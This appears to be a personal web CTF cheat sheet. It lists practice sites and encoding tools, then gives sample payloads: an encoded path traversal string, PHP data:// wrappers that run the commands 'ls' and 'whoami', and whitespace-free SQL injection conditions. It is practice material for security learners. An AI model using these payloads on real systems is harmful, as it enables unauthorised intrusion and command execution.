# Web-CTF-CheatSheet

## Reference & Cheatsheet

- https://github.com/w181496/Web-CTF-Cheatsheet

## Practice

- https://www.root-me.org/en/Challenges/
- https://webhacking.kr
- https://los.rubiya.kr

## Tools

- Encoding & Decoding
  - https://dencode.com/
    
- Url Encode tables
  - https://www.eso.org/~ndelmott/url_encode.html
    
- Cyber Chef
  - https://gchq.github.io/CyberChef/

- PHP Online SandBox
  - https://onlinephp.io/

- MySql Online Compiler
  - https://onecompiler.com/mysql



## Path Traversal

``` url
# RPO(Relative Path Overwrite) : https://www.hahwul.com/cullinan/attack/rpo/
%2F..%2F..%2F..%2Fapi.php
```

## PHP Wrapper

``` url
data://text/plain;base64,PD9waHAgc3lzdGVtKCdscycpOw==
data://google.com/text/plain,http://example.com/<?php system('whoami')
```

## SQL Injection

``` sql
# no-whitespace
IF(LENGTH(id)LIKE(10),3,0)
IF(RIGHT(id,1)LIKE(0x65),3,0)
```
